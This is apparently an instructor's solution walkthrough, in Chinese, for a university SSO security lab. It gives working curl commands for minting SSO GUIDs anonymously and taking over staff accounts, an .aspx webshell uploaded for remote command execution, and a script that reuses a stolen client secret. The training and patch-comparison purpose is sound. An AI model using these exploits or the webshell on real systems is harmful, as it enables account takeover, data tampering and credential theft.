# PoC 實作教學（macOS）

本文件是講師用的完整解答，請勿發給學員。

本文件用 Mac 的終端機，從零開始走完 Lab 的兩條攻擊鏈。每一步都列出要輸入的指令、實際跑出來的結果，以及這一步拿到的東西在下一步怎麼用。

- 第一條鏈：官網人員名錄 → 匿名呼叫 `GetGUIDValue` → 教務系統免密登入 → 三面旗標
- 第二條鏈：同一個 GUID 漏洞登入場地借用系統 → M050 上傳 `.aspx` → 伺服器端執行 → 讀取 `web.config`（第四面旗標）→ 用偷到的介接密鑰從伺服器內部呼叫 SSO

文中的輸出都是在一套剛重置的 Lab 上實際執行的結果。GUID、Session、存檔名稱、密鑰與旗標每次都會不同，請以你自己的輸出為準。

## 環境準備

### 需要的工具

全部是 macOS 內建的指令，不需要安裝任何套件：`curl`、`xmllint`、`awk`、`sed`、`grep`、`paste`、`tr`、`cut`、`uuidgen`、`open`。終端機用預設的 zsh。

### zsh 的三個注意事項

| 狀況 | 原因 | 做法 |
|---|---|---|
| `zsh: no matches found: https://…?WSDL` | zsh 把 `?` 當成萬用字元 | 網址一律用引號包起來 |
| 欄位名稱裡的 `$ContentPlaceHolder1` 消失 | 雙引號內 `$` 會被當成變數 | 含 `$` 的欄位名稱用單引號，或寫成 `\$` |
| 指令裡的 `!!` 被換成上一個指令 | 互動模式下雙引號內的 `!` 會觸發歷史展開 | 含 `!` 的字串用單引號 |

### 工作目錄與網域變數

```zsh
export D=nclu.yuan-tw.net
mkdir -p ~/nclu-poc && cd ~/nclu-poc
curl -sI "https://sso.$D/SSOWS/SSOGUID.asmx" | grep -iE '^(HTTP|server|x-aspnet|x-powered)'
```

結果：

```
HTTP/2 200
server: Microsoft-IIS/10.0
x-aspnet-version: 4.0.30319
x-powered-by: ASP.NET
```

連得上，而且看起來是 IIS 上的 ASP.NET。之後所有指令都在 `~/nclu-poc` 裡執行，產生的檔案也都放在這裡。

### 內部憑證模式

Lab 若設定為 `LAB_TLS=internal`（沒有正式憑證），先下載根憑證並讓 curl 使用：

```zsh
curl -s -o nclu-lab-root.crt "http://ca.$D/root.crt"
export CURL_CA_BUNDLE=~/nclu-poc/nclu-lab-root.crt
```

瀏覽器要信任這張憑證，雙擊 `nclu-lab-root.crt` 匯入「鑰匙圈存取」，並把它設為「永遠信任」。Lab 使用 Let's Encrypt 正式憑證時跳過這一步。

## 第一條鏈：教務系統免密登入

### 1. 人員名錄偵察

```zsh
for u in AA-REG CC-SYS GA-GEN; do
  echo "== $u"
  curl -s "https://www.$D/units/$u" \
    | awk '/<tbody>/,/<\/tbody>/' \
    | sed -E 's/<span class="en"[^<]*<\/span>//; s/<[^>]+>//g; s/^ +//' \
    | grep -v '^$' | paste - - - - -
done
```

這段指令把官網單位頁的人員表格轉成一人一行：取出 `<tbody>`、去掉 HTML 標籤與空行，再用 `paste` 每 5 行併成一行（姓名、職稱、分機、Email、業務職掌）。

結果：

```
== AA-REG
王淑芬	組長	1111	wangsf@nclu.yuan-tw.net	註冊組業務綜理、學位授予、畢業資格審核
林雅婷	專員	1112	linyt@nclu.yuan-tw.net	學生成績登錄與管理、成績更正、歷年成績單核發、學分抵免
李家豪	組員	1113	lichh@nclu.yuan-tw.net	學籍異動（休學、退學、復學）、學生證、在學證明
== CC-SYS
陳彥宏	組長	1611	chenyh@nclu.yuan-tw.net	校務資訊系統規劃維護、教務系統帳號權限管理、校園單一登入（SSO）子系統介接
賴冠宇	工程師	1612	laiky@nclu.yuan-tw.net	學務系統、總務財產系統維護
== GA-GEN
江國華	組長	1311	chiangkh@nclu.yuan-tw.net	事務組業務綜理、校園安全、汽機車停車證核發
楊淑惠	組員	1312	yangsh@nclu.yuan-tw.net	場地借用、清潔維護、公務車派遣
```

拿到的東西：三個目標帳號。官網的「全校統一帳號說明」寫明 Email 前綴就是帳號。

| 帳號 | 為什麼是目標 |
|---|---|
| `linyt` | 業務職掌有「成績登錄與管理、成績更正」，教務系統裡應該有成績管理權限 |
| `chenyh` | 負責「教務系統帳號權限管理」，應該是教務系統管理者 |
| `yangsh` | 負責「場地借用」，第二條鏈會用到；其實任何教職員都可以 |

下一步：找出能把帳號變成登入狀態的入口。

### 2. Web Service 位址

```zsh
curl -s "https://www.$D/docs/sso-integration" | grep -oE 'https://sso\.[^<"` ]+asmx[^<"` ]*' | sort -u
curl -s "https://sso.$D/robots.txt"
```

結果：

```
https://sso.nclu.yuan-tw.net/SSOWS/SSOGUID.asmx
https://sso.nclu.yuan-tw.net/SSOWS/SSOGUID.asmx?WSDL

User-agent: *
Disallow: /SSOWS/
Disallow: /Admin/
```

官網計網中心的「SSO 子系統介接說明」直接寫出了服務位址，`robots.txt` 也透露了 `/SSOWS/` 目錄。介接說明還描述了登入流程：入口網站呼叫 `GetGUIDValue` 產生 GUID，把瀏覽器導向子系統的 `Login.aspx?GUID=`，子系統再用 `GetUserIdByGUID` 反查帳號。

下一步：讀 WSDL，看每個方法要不要驗證。

### 3. WSDL 分析

```zsh
curl -s "https://sso.$D/SSOWS/SSOGUID.asmx?WSDL" -o ssoguid.wsdl
for op in HelloWorld GetGUIDValue GetUserIdByGUID AuthenticateUser GetUserProfile; do
  n=$(xmllint --xpath "count(//*[local-name()='binding'][@name='SSOGUIDSoap']/*[local-name()='operation'][@name='$op']//*[local-name()='header'])" ssoguid.wsdl)
  echo "$op  AuthHeader=$n"
done
```

這段指令用 `xmllint` 數每個方法在 SOAP binding 裡宣告了幾個 `soap:header`（`AuthHeader` 驗證標頭）。

結果：

```
HelloWorld  AuthHeader=0
GetGUIDValue  AuthHeader=0
GetUserIdByGUID  AuthHeader=2
AuthenticateUser  AuthHeader=2
GetUserProfile  AuthHeader=2
```

反查帳號、驗證密碼、查個人資料都要帶 `AuthHeader`，偏偏產生 GUID 的 `GetGUIDValue` 不用。也可以用瀏覽器開 `https://sso.nclu.yuan-tw.net/SSOWS/SSOGUID.asmx?op=GetGUIDValue`，範例請求裡同樣沒有 `soap:Header`。

下一步：匿名呼叫 `GetGUIDValue`。

### 4. 匿名鑄造 GUID

先把 SOAP 請求存成檔案：

```zsh
cat > soap.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetGUIDValue xmlns="http://tempuri.org/">
      <strUserId>linyt</strUserId>
    </GetGUIDValue>
  </soap:Body>
</soap:Envelope>
EOF
curl -s "https://sso.$D/SSOWS/SSOGUID.asmx" \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "http://tempuri.org/GetGUIDValue"' \
  --data-binary @soap.xml | xmllint --format -
```

結果：

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <soap:Body>
    <GetGUIDValueResponse xmlns="http://tempuri.org/">
      <GetGUIDValueResult>86eae92e-f609-4977-a00a-f05b0639ef27</GetGUIDValueResult>
    </GetGUIDValueResponse>
  </soap:Body>
</soap:Envelope>
```

沒有帳號、密碼、Cookie，伺服器就替 `linyt` 產生了一組 GUID。之後要一直用到，把它包成函式：

```zsh
mint() {
  sed "s/linyt/$1/" soap.xml \
    | curl -s "https://sso.$D/SSOWS/SSOGUID.asmx" \
        -H 'Content-Type: text/xml; charset=utf-8' \
        -H 'SOAPAction: "http://tempuri.org/GetGUIDValue"' \
        --data-binary @- \
    | grep -oE '<GetGUIDValueResult>[^<]+' | cut -d'>' -f2
}
mint linyt
mint chenyh
```

結果：

```
6a03ef93-5011-42b2-8aa2-5cf5e0de3d0b
043e0d5e-77f4-4e0a-bfba-f869bc38f162
```

對照組：匿名呼叫需要驗證的 `GetUserIdByGUID`，會被拒絕。

```zsh
G=$(mint linyt)
curl -s "https://sso.$D/SSOWS/SSOGUID.asmx" \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "http://tempuri.org/GetUserIdByGUID"' \
  --data-binary "<soap:Envelope xmlns:soap=\"http://schemas.xmlsoap.org/soap/envelope/\"><soap:Body><GetUserIdByGUID xmlns=\"http://tempuri.org/\"><strGUID>$G</strGUID><strAudience/></GetUserIdByGUID></soap:Body></soap:Envelope>" \
  | grep -oE '<faultstring>[^<]*'
```

```
<faultstring>Unauthorized client.
```

同一個服務只有 `GetGUIDValue` 忘了檢查。下一步：把 GUID 交給子系統。GUID 預設 120 秒內有效，逾時就重新 `mint`。

### 5. 錯誤回應差異

先看教務系統對不合法的 GUID 怎麼反應，確認它真的會反查 GUID：

```zsh
for g in AAAA "$(uuidgen | tr A-Z a-z)"; do
  echo "== GUID=$g"
  curl -s -D h.txt -o p.html "https://acade.$D/NCLU/Login.aspx?GUID=$g"
  echo "Set-Cookie 數量：$(grep -ci '^set-cookie' h.txt)"
  grep -oE "alert\('[^']+'\)" p.html
done
```

結果：

```
== GUID=AAAA
Set-Cookie 數量：0
alert('GUID資料型態錯誤!')
== GUID=db337136-6992-4c14-b8f7-7c9250367130
Set-Cookie 數量：0
alert('Timeout Error!')
```

格式錯誤與「查無此 GUID」的訊息不同，兩者都不發 Cookie。隨機產生的 GUID 有 122 bit，猜不到；要拿到合法 GUID 只能靠第 4 步的鑄造。

### 6. 接管 linyt

```zsh
G=$(mint linyt)
curl -s -D linyt.hdr -c linyt.txt -o linyt.html "https://acade.$D/NCLU/Login.aspx?GUID=$G"
grep -iE '^(HTTP|set-cookie)' linyt.hdr | cut -c1-110
grep -o "top.location.href = 'MainFrame.aspx'" linyt.html
```

`-c linyt.txt` 把伺服器發的 Cookie 存進檔案，之後的請求用 `-b linyt.txt` 帶上。

結果：

```
HTTP/2 200
set-cookie: ASP.NET_SessionId=shcvfhkgp31pnn1b5mao2hqm; HttpOnly; Path=/; SameSite=Lax
set-cookie: .ASPXAUTH=DB4F62FB0E7CB4A4F06BDDC71626705E4370F8BA26B78F692DF656BF6696E97B0673F87A4273345094AD6E80
top.location.href = 'MainFrame.aspx'
```

拿到 `linyt` 的 `.ASPXAUTH`（30 分鐘有效），頁面要瀏覽器跳到教務系統主畫面。

想在瀏覽器裡操作的話，用 `open` 讓預設瀏覽器直接帶 GUID 登入：

```zsh
open "https://acade.$D/NCLU/Login.aspx?GUID=$(mint linyt)"
```

瀏覽器的登入狀態與 curl 的 `linyt.txt` 互不相干，兩邊可以同時使用。

### 7. 以 linyt 身分取得兩面旗標

先看選單，知道這個身分能用哪些功能：

```zsh
curl -s -b linyt.txt "https://acade.$D/NCLU/Menu.aspx" \
  | grep -oE '<a href="[^"]+">[^<]+' | sed -E 's/<a href="([^"]+)">/\1  /'
```

```
Home.aspx  首頁
PUB/Announcements.aspx  公告事項
PUB/CourseQuery.aspx  全校課程查詢
PUB/Profile.aspx  個人資料
REG/StudentQuery.aspx  學生學籍查詢
REG/GradeMaintain.aspx  成績維護
REG/Corrections.aspx  成績更正紀錄
```

出現了 `REG/`（註冊組）的三個功能，`linyt` 確實有成績管理權限。學生帳號看不到這三項。

公告清單：

```zsh
curl -s -b linyt.txt "https://acade.$D/NCLU/PUB/Announcements.aspx" \
  | grep -oE '<a href="Announcements.aspx\?id=[0-9]+">[^<]+' | sed -E 's/<a href="([^"]+)">/\1  /'
```

```
Announcements.aspx?id=1  115學年度第2學期初選開放
Announcements.aspx?id=4  教務系統帳號權限年度清查
Announcements.aspx?id=5  寒假期間教務處服務時間
Announcements.aspx?id=6  114學年度第2學期成績更正截止
```

編號跳過 2 與 3，那兩則是給學生與教師的公告。第 4 則是只有教職員看得到的內部公告：

```zsh
curl -s -b linyt.txt "https://acade.$D/NCLU/PUB/Announcements.aspx?id=4" | grep -oE '[^>]*NCLU\{[^}]+\}'
curl -s -b linyt.txt "https://acade.$D/NCLU/REG/Corrections.aspx" | grep -oE '[^>]*NCLU\{[^}]+\}'
```

```
本次清查追蹤碼：NCLU{55jyu0eydwoxugkzqteqe23u}
內部稽核追蹤碼：NCLU{gaz4qnv7yzo3s412rw2dy2yk}
```

第一行是 `FLAG_STAFF_ANN`（任一教職員可得），第二行是 `FLAG_REG`（成績更正紀錄，只有註冊組看得到）。

影響展示：用第 6 步的 `open` 指令以 `linyt` 身分開啟教務系統，在「成績維護」修改任一學生的成績並填寫理由。成績更正紀錄會以 `linyt` 的名義留下紀錄。課堂示範完請改回原分數。

### 8. 接管 chenyh 取得系統參數

```zsh
G=$(mint chenyh)
curl -s -c chenyh.txt -o /dev/null "https://acade.$D/NCLU/Login.aspx?GUID=$G"
curl -s -b chenyh.txt "https://acade.$D/NCLU/SYS/Params.aspx" \
  | tr -d '\n' | sed -E 's#</tr>#|#g' | tr '|' '\n' \
  | sed -E 's/<[^>]+>/ /g; s/ +/ /g; s/^ //' | grep -E '^(acade|lab)\.'
```

表格的每一列跨了好幾行，所以先刪掉換行、再以 `</tr>` 切成一列一行，最後去掉標籤。

結果：

```
acade.enroll.max_credits 25 每學期學分上限 chenyh 2026/12/19 12:57 編輯
acade.enroll.min_credits 9 每學期學分下限 chenyh 2026/12/19 12:57 編輯
acade.grade.pass_score 60 及格分數 chenyh 2026/12/19 12:57 編輯
acade.maintenance false 維護模式 chenyh 2026/12/19 12:57 編輯
acade.session.timeout_minutes 30 登入逾時（分鐘） chenyh 2026/12/19 12:57 編輯
acade.sso.client_id ACADE 單一登入介接帳號 chenyh 2026/12/19 12:57 編輯
acade.sso.ws_url http://sso:8000/SSOWS/SSOGUID.asmx 單一登入 Web Service 位址 chenyh 2026/12/19 12:57 編輯
lab.flag NCLU{qh4pm9irpl9hysk67i4mbt63} 系統識別碼 chenyh 2026/12/19 12:57
```

`lab.flag` 是 `FLAG_SYS`。第一條鏈的三面旗標到齊。

這一頁也透露了一件事：教務系統以 `ACADE` 這個介接帳號呼叫內部的 `http://sso:8000/SSOWS/SSOGUID.asmx`。內部網址從外面連不到，但它說明了子系統之間是用帶密鑰的 SOAP 溝通。第二條鏈會從另一個子系統拿到這種密鑰。

## 第二條鏈：場地借用系統上傳導致伺服器端執行

### 9. 以 GUID 登入場地借用系統

入口網站的「場地借用系統」與官網總務處公告指向 `https://ccsys.nclu.yuan-tw.net/GA/Space/`。它用同一套 GUID 登入，所以直接沿用 `mint`：

```zsh
G=$(mint yangsh)
curl -s -D space.hdr -c space.txt -o /dev/null "https://ccsys.$D/GA/Space/login.aspx?GUID=$G"
grep -iE '^(HTTP|location|set-cookie)' space.hdr
```

結果：

```
HTTP/2 302
location: /GA/Space/Default.aspx
set-cookie: ASP.NET_SessionId=77302844C0E6BC5399F174EC; path=/GA/Space
```

這個系統的登入成功時回 302，並用 `ASP.NET_SessionId`（Session）記住身分，和教務系統的 `.ASPXAUTH` 不同。看看教職員有哪些管理功能：

```zsh
curl -s -b space.txt "https://ccsys.$D/GA/Space/Default.aspx" \
  | grep -oE '<a href="M0[0-9]+\.aspx">[^<]+' | sed -E 's/<a href="([^"]+)">/\1  /'
```

```
M010.aspx  M010 場地資料維護
M020.aspx  M020 借用申請審核
M050.aspx  M050 場地借用辦法管理
M020.aspx  前往審核
```

任何教職員都能進 M 系列管理頁（用 `mint b11305018` 換成學生帳號登入，選單裡沒有這三項，直接開會被擋）。M050 有檔案上傳。

### 10. M050 表單欄位

```zsh
curl -s -b space.txt -c space.txt "https://ccsys.$D/GA/Space/M050.aspx" -o m050.html
grep -oE '<input[^>]+>' m050.html | awk '{
  t = n = ""
  if (match($0, /type="[^"]+"/)) t = substr($0, RSTART + 6, RLENGTH - 7)
  if (match($0, /name="[^"]+"/)) n = substr($0, RSTART + 6, RLENGTH - 7)
  print t "\t" n
}'
```

結果：

```
hidden	__VIEWSTATE
hidden	ctl00$ContentPlaceHolder1$Edit_Status
hidden	ctl00$ContentPlaceHolder1$Hid_FN
hidden	ctl00$ContentPlaceHolder1$Hid_DocId
text	ctl00$ContentPlaceHolder1$txtTitle
file	ctl00$ContentPlaceHolder1$FileUpload1
submit	ctl00$ContentPlaceHolder1$But_Upload
submit	ctl00$ContentPlaceHolder1$But_Cancel
hidden	__EVENTARGUMENT
hidden	__EVENTVALIDATION
hidden	__EVENTTARGET
```

這是 ASP.NET WebForms 的表單：`ctl00$ContentPlaceHolder1$` 前綴由 Master Page 自動產生。送出時要帶回 `__VIEWSTATE` 與 `__EVENTVALIDATION`，否則伺服器會拒絕；`But_Upload` 決定觸發哪個按鈕的事件。

把上傳包成函式：每次先重新取得表單（`__VIEWSTATE` 會變），再以 multipart 送出，最後印出 `swal()` 訊息與伺服器存的檔名（隱藏欄位 `Hid_FN`）。

```zsh
upload() {   # 用法：upload <本機檔案> <標題>
  curl -s -b space.txt -c space.txt "https://ccsys.$D/GA/Space/M050.aspx" -o m050.html
  local args=() f v
  for f in __VIEWSTATE __EVENTVALIDATION; do
    v=$(sed -nE "s/.*name=\"$f\" id=\"$f\" value=\"([^\"]*)\".*/\1/p" m050.html)
    args+=(--form-string "$f=$v")
  done
  curl -s -b space.txt -c space.txt "https://ccsys.$D/GA/Space/M050.aspx" "${args[@]}" \
    --form-string 'ctl00$ContentPlaceHolder1$Edit_Status=New' \
    --form-string "ctl00\$ContentPlaceHolder1\$txtTitle=$2" \
    -F "ctl00\$ContentPlaceHolder1\$FileUpload1=@$1;type=application/octet-stream" \
    --form-string 'ctl00$ContentPlaceHolder1$But_Upload=儲存' \
    -o up.html
  grep -oE "swal\('[^']+'\)" up.html
  sed -nE 's/.*name="ctl00\$ContentPlaceHolder1\$Hid_FN"[^>]*value="([^"]*)".*/\1/p' up.html
}
```

`--form-string` 會把值原樣送出；`-F` 只用在檔案欄位。

### 11. 正常檔案對照

```zsh
printf '%%PDF-1.4\n%% test\n' > rules.pdf
upload rules.pdf '借用辦法測試'
```

```
swal('已存檔完成!!')
j8h2xdy6jf.pdf
```

檔名被換成 10 碼隨機字元，但副檔名保留了使用者給的 `.pdf`。存檔位置是網站底下的 `Documents/`，所以 `https://ccsys.nclu.yuan-tw.net/GA/Space/Documents/j8h2xdy6jf.pdf` 可以直接下載。

下一步：副檔名照抄的話，上傳 `.aspx` 會怎樣？

### 12. 良性探針

探針只做一個算術，不讀寫任何東西：

```zsh
printf 'xqzz<%%=7*6%%>xqzz' > probe.aspx
cat probe.aspx; echo
P=$(upload probe.aspx '場地借用辦法（修正草案）' | tail -1)
echo "存檔名稱：$P"
curl -s -w '\nHTTP %{http_code}，%{size_download} bytes\n' "https://ccsys.$D/GA/Space/Documents/$P"
```

`printf` 裡的 `%%` 代表一個 `%`，檔案內容是 `xqzz<%=7*6%>xqzz`。

結果：

```
xqzz<%=7*6%>xqzz
存檔名稱：g8szui86j8.aspx
xqzz42xqzz
HTTP 200，10 bytes
```

上傳的是 16 bytes 的原文，讀回來卻是 10 bytes 的 `xqzz42xqzz`。如果伺服器只是把檔案當靜態檔回傳，會看到原本的 `<%=7*6%>`；回傳 `42` 代表 ASP.NET 把它編譯並執行了。這個請求沒有帶 Cookie，執行不需要登入。

下一步：把算術換成執行系統指令的程式。

### 13. webshell

```zsh
cat > help.aspx <<'EOF'
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
void Page_Load(object sender, EventArgs e) {
    var cmd = (Request["c"] ?? "id").Replace("\"", "\\\"");
    var psi = new ProcessStartInfo("/bin/sh", "-c \"" + cmd + " 2>&1\"");
    psi.WorkingDirectory = Server.MapPath("~/");
    psi.RedirectStandardOutput = true;
    psi.StandardOutputEncoding = System.Text.Encoding.UTF8;
    psi.UseShellExecute = false;
    Response.ContentType = "text/plain; charset=utf-8";
    Response.Write(Process.Start(psi).StandardOutput.ReadToEnd());
}
</script>
EOF
W=$(upload help.aspx '場地借用常見問題' | tail -1)
echo "webshell：Documents/$W"
run() { curl -s -G "https://ccsys.$D/GA/Space/Documents/$W" --data-urlencode "c=$1"; }
run 'id; hostname; uname -sr; pwd'
```

這個 webshell 把參數 `c` 交給 `/bin/sh -c` 執行，工作目錄設成網站根目錄，並把 stderr 一起回傳。`run` 函式用 `-G --data-urlencode` 把指令編碼後放進網址。

結果：

```
webshell：Documents/0z24md0ggg.aspx
uid=10002(iis) gid=999(iis) groups=999(iis)
ga-web01
Linux 6.18.44-fc-v3140
/srv/www/GA/Space
```

以 `iis` 身分在主機 `ga-web01` 上執行指令。Lab 的 ASP.NET 實際跑在 Linux 的 Mono 上，所以網路上常見呼叫 `cmd.exe` 的 webshell 要改成 `/bin/sh`。

### 14. 伺服器上的檔案

```zsh
run 'ls -la; ls Documents | head -5'
```

結果（節錄）：

```
drwxr-xr-x 2 root root 4096 Dec 18 21:38 App_Code
drwxr-xr-x 2 iis  iis  4096 Dec 19 12:58 Documents
-rw-r--r-- 1 root root 2579 Dec 18 21:36 M050.aspx
-rw-r--r-- 1 root root 6526 Dec 18 21:37 M050.aspx.cs
drwxr-xr-x 2 root root 4096 Dec 18 22:13 bin
-rw-r--r-- 1 root root 1138 Dec 19 12:57 web.config
0z24md0ggg.aspx
g8szui86j8.aspx
j8h2xdy6jf.pdf
k7d2m9qx4a.pdf
p3w8e1rt6b.pdf
```

整個網站的原始碼都在這裡（例如 `M050.aspx.cs`，可以用 `run 'cat M050.aspx.cs'` 讀出上傳邏輯，在報告的根因分析引用）。只有 `Documents/` 屬於 `iis`，其他檔案 `iis` 只能讀。`web.config` 從外面直接下載會被 ASP.NET 擋下，但在伺服器上讀得到：

```zsh
run 'grep -E "connectionString|SsoWsUrl|SsoClient|SystemTag" web.config'
```

```
    <add name="SpaceDb" connectionString="Data Source=/srv/data/space.db;Version=3;Pooling=True;Max Pool Size=20;" />
    <add key="SsoWsUrl" value="http://sso:8000/SSOWS/SSOGUID.asmx" />
    <add key="SsoClientId" value="SPACE" />
    <add key="SsoClientSecret" value="hTHeSnEMONbanZU5u6caZCoSmDAJRj82" />
    <add key="SystemTag" value="NCLU{pd6jfv0257byo4svue6fhhj8}" />
```

`SystemTag` 是第四面旗標 `FLAG_RCE`。同一個檔案裡還有資料庫路徑，以及場地借用系統呼叫 SSO 用的介接帳號 `SPACE` 與密鑰。

下一步：這把密鑰能拿來做什麼？

### 15. 用偷到的介接密鑰呼叫 SSO

先從 Mac 直接用這把密鑰呼叫 `GetUserProfile`：

```zsh
SECRET=$(run 'grep SsoClientSecret web.config' | sed -nE 's/.*value="([^"]+)".*/\1/p')
curl -s "https://sso.$D/SSOWS/SSOGUID.asmx" \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "http://tempuri.org/GetUserProfile"' \
  --data-binary "<soap:Envelope xmlns:soap=\"http://schemas.xmlsoap.org/soap/envelope/\"><soap:Header><AuthHeader xmlns=\"http://tempuri.org/\"><ClientId>SPACE</ClientId><ClientSecret>$SECRET</ClientSecret></AuthHeader></soap:Header><soap:Body><GetUserProfile xmlns=\"http://tempuri.org/\"><strUserId>chenyh</strUserId></GetUserProfile></soap:Body></soap:Envelope>" \
  | grep -oE '<faultstring>[^<]*'
```

```
<faultstring>Unauthorized client.
```

密鑰是對的，但 SSO 只接受來自子系統伺服器網段的介接呼叫，Mac 的 IP 不在名單內。

改從已經控制的伺服器發出請求。先確認伺服器看得到誰：

```zsh
run 'getent hosts sso db acade www || true'
```

```
172.30.82.2     sso
```

這台伺服器只解析得到 `sso`，資料庫與其他系統都不在它的網路上。伺服器有 python3，把一支查詢腳本當成「文件」上傳，再用 webshell 執行：

```zsh
cat > profile.py <<'EOF'
import re, sys, urllib.request
secret = re.search(r'SsoClientSecret" value="([^"]+)', open("web.config").read()).group(1)
body = f"""<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
<soap:Header><AuthHeader xmlns="http://tempuri.org/"><ClientId>SPACE</ClientId><ClientSecret>{secret}</ClientSecret></AuthHeader></soap:Header>
<soap:Body><GetUserProfile xmlns="http://tempuri.org/"><strUserId>{sys.argv[1]}</strUserId></GetUserProfile></soap:Body></soap:Envelope>"""
req = urllib.request.Request("http://sso:8000/SSOWS/SSOGUID.asmx", body.encode(),
    {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": '"http://tempuri.org/GetUserProfile"'})
xml = urllib.request.urlopen(req).read().decode()
for k, v in re.findall(r"<(\w+)>([^<]*)</\1>", xml):
    print(f"{k:12} {v}")
EOF
PY=$(upload profile.py '場地借用系統操作說明' | tail -1)
echo "上傳的腳本：Documents/$PY"
run "python3 Documents/$PY chenyh"
```

結果：

```
上傳的腳本：Documents/p48zdogxne.py
UserId       chenyh
DisplayName  陳彥宏
AccountType  staff
UnitCode     CC-SYS
UnitName     系統發展組
Title        組長
Email        chenyh@nclu.yuan-tw.net
Status       active
```

同一把密鑰，從伺服器發出就被接受了。上傳功能在這裡又用了一次：它不只能放 webshell，也能把工具送上伺服器。

`SPACE` 介接帳號只被允許呼叫 `GetUserIdByGUID` 與 `GetUserProfile`，所以能做的是查詢任何帳號的個人資料，不能用它簽發 GUID。Lab 的橫向移動到此為止；真實環境中，`web.config` 的資料庫連線字串與介接密鑰往往是深入內網的起點。

## 清理與報告

本次上傳到 `Documents/` 的檔案都要列進報告：

| 檔案 | 用途 |
|---|---|
| `j8h2xdy6jf.pdf` | 正常檔案對照 |
| `g8szui86j8.aspx` | 良性探針 |
| `0z24md0ggg.aspx` | webshell |
| `p48zdogxne.py` | 呼叫 SSO 的查詢腳本 |

可以在瀏覽器以教職員身分開啟 M050 刪除這些檔案，或由講師執行 `scripts/reset.sh` 重置整套環境。教務系統的成績如果改過，請改回原分數。

## 修補模式對照

講師以 `LAB_MODE=patched docker compose up -d` 切換後，用同樣的指令重跑：

第 4 步的匿名鑄造：

```zsh
curl -s "https://sso.$D/SSOWS/SSOGUID.asmx" \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "http://tempuri.org/GetGUIDValue"' \
  --data-binary @soap.xml | xmllint --format - | grep -E 'faultcode|faultstring'
```

```
      <faultcode>soap:Client</faultcode>
      <faultstring>Unauthorized client.</faultstring>
```

漏洞模式時上傳的探針與 webshell：

```zsh
curl -s -w '\nHTTP %{http_code}，%{size_download} bytes\n' "https://ccsys.$D/GA/Space/Documents/$P"
curl -s -G "https://ccsys.$D/GA/Space/Documents/$W" --data-urlencode 'c=id' | head -3
```

```
xqzz<%=7*6%>xqzz
HTTP 200，16 bytes
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
```

兩個檔案都只回傳原始內容，沒有被執行。

| 位置 | 修補後的行為 |
|---|---|
| `GetGUIDValue` | 必須帶 `PORTAL` 介接帳號的 `AuthHeader`，且來源要在校內伺服器網段 |
| 子系統的 GUID 登入 | 只接受入口網站簽發、對象相符、30 秒內、一次性的 GUID |
| 場地借用系統 M 系列 | 只有總務處事務組能進 |
| M050 上傳 | 副檔名白名單、檔頭比對、存檔副檔名由伺服器決定 |
| `Documents/` | 放 `web.config` 清掉 handler，所有檔案一律當靜態檔 |

## 疑難排解

| 狀況 | 原因與處理 |
|---|---|
| `zsh: no matches found` | 網址沒加引號，zsh 把 `?` 當萬用字元 |
| `curl: (60) SSL certificate problem` | Lab 用內部憑證，照「內部憑證模式」設定 `CURL_CA_BUNDLE` |
| 教務系統或場地借用系統回 `Timeout Error!` | GUID 超過 120 秒，重新 `mint` |
| `upload` 沒有印出 `swal('已存檔完成!!')` | Session 過期（30 分鐘），重新做第 9 步登入 |
| 上傳後第一次讀 `.aspx` 很慢 | ASP.NET 第一次要編譯，約 1–3 秒 |
| webshell 沒有輸出 | 指令要用 `/bin/sh` 能執行的寫法；錯誤訊息已經用 `2>&1` 一起回傳，檢查拼字 |

## 一鍵腳本

同樣的流程寫成腳本，放在 `solutions/`：

- `solutions/exploit.sh`：第一條鏈最小 PoC（鑄造 GUID ＋ 教務系統登入）
- `solutions/exploit_rce.sh`：第二條鏈最小 PoC（登入場地借用系統 ＋ 上傳探針 ＋ 回讀）
- `solutions/exploit.py`：兩條鏈完整自動化，取得四面旗標

兩支 `.sh` 只用 macOS 內建指令，可以在 Mac 上直接執行：

```zsh
LAB_DOMAIN=nclu.yuan-tw.net bash solutions/exploit.sh linyt
LAB_DOMAIN=nclu.yuan-tw.net bash solutions/exploit_rce.sh yangsh
```

`exploit.py` 需要 python3 與 requests 套件，在 Lab 的攻擊端工作站裡用 `solutions/run.sh` 執行最方便。
